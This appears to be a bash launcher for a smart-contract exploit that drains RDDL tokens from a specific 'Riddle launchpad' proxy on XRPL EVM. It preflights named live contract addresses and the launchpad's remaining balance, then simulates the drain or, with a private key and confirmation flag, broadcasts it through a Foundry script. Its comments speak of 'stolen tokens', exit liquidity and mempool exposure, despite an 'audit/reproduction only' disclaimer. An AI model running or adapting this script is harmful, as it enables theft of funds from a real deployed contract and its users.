#!/usr/bin/env bash
# EX-84 Riddle launchpad approval() drain — XRPL EVM (chain id 1440000)
# DEFAULT = DRY-RUN (simulation only; no signing/broadcast).
# Live broadcast requires: --broadcast AND CONFIRM_BROADCAST=YES_BROADCAST_EX84 AND PRIVATE_KEY.
# WARNING: NO-GO verdict. Current stolen tokens have ZERO observable exit liquidity (realizable $0);
# this package is for audit/reproduction only. XRPL EVM has no verified private mempool relay.
set -euo pipefail
cd "$(dirname "$0")"

MODE="dry-run"
if [[ "${1:-}" == "--broadcast" ]]; then MODE="broadcast"; shift || true; elif [[ "${1:-}" == "--dry-run" ]]; then shift || true; fi
: "${RPC_URL:?ABORT: export RPC_URL (XRPL EVM RPC, chain id must be 1440000)}"

CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
[[ "$CHAIN_ID" == "1440000" ]] || { echo "ABORT: RPC_URL chain id is $CHAIN_ID, expected 1440000 (XRPL EVM)" >&2; exit 2; }

PROXY=0x3A217FDE60234894b2A1Bfb689CCc0Db775C78BF
IMPL=0xEE830BEfC8D607E73c58B0A56c7EF3b825C86B06
RDDL=0x75832363D5bA0d8EbE0DBC58a1d6448B615a9B7d
IMPL_LC="${IMPL,,}"
IMPL_SLOT="$(cast storage "$PROXY" 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc --rpc-url "$RPC_URL")"
[[ "${IMPL_SLOT,,}" == "0x000000000000000000000000${IMPL_LC:2}" ]] || { echo "ABORT: EIP-1967 implementation slot changed: $IMPL_SLOT" >&2; exit 2; }
IMPL_HASH="$(cast keccak "$(cast code "$IMPL" --rpc-url "$RPC_URL")")"
[[ "$IMPL_HASH" == "0xff624533d829c9f2ae8d1d29dcdadc7bc102842e482560c19e8008dca369c44e" ]] || { echo "ABORT: implementation codehash changed: $IMPL_HASH" >&2; exit 2; }
BAL="$(cast call "$RDDL" 'balanceOf(address)(uint256)' "$PROXY" --rpc-url "$RPC_URL" | awk '{print $1}')"
[[ "$BAL" =~ ^[0-9]+$ && "$BAL" != "0" ]] || { echo "ABORT: launchpad rddl balance is $BAL (already drained)" >&2; exit 2; }
echo "Preflight OK: chain=1440000 proxyImpl=$IMPL implCodehash=$IMPL_HASH launchpadRddl=$BAL"

if [[ "$MODE" == "broadcast" ]]; then
  [[ "${CONFIRM_BROADCAST:-}" == "YES_BROADCAST_EX84" ]] || { echo "ABORT: live broadcast requires CONFIRM_BROADCAST=YES_BROADCAST_EX84" >&2; exit 2; }
  : "${PRIVATE_KEY:?ABORT: export PRIVATE_KEY locally for broadcast (never put it in a file)}"
  SUBMIT_RPC="${PRIVATE_RPC_URL:-$RPC_URL}"
  SUBMIT_CHAIN="$(cast chain-id --rpc-url "$SUBMIT_RPC")"
  [[ "$SUBMIT_CHAIN" == "1440000" ]] || { echo "ABORT: submit RPC chain id $SUBMIT_CHAIN != 1440000" >&2; exit 2; }
  echo "BROADCAST ENABLED via $SUBMIT_RPC (public mempool risk; no private relay verified on XRPL EVM)."
  forge script script/Execute.s.sol:Execute --rpc-url "$SUBMIT_RPC" --broadcast --slow -vvvv
else
  echo "DRY-RUN: simulating on RPC_URL with optional FORK_BLOCK=${FORK_BLOCK:-latest}; no signing/broadcast."
  if [[ -n "${FORK_BLOCK:-}" ]]; then
    forge script script/Execute.s.sol:Execute --rpc-url "$RPC_URL" --fork-block-number "$FORK_BLOCK" -vvvv
  else
    forge script script/Execute.s.sol:Execute --rpc-url "$RPC_URL" -vvvv
  fi
fi
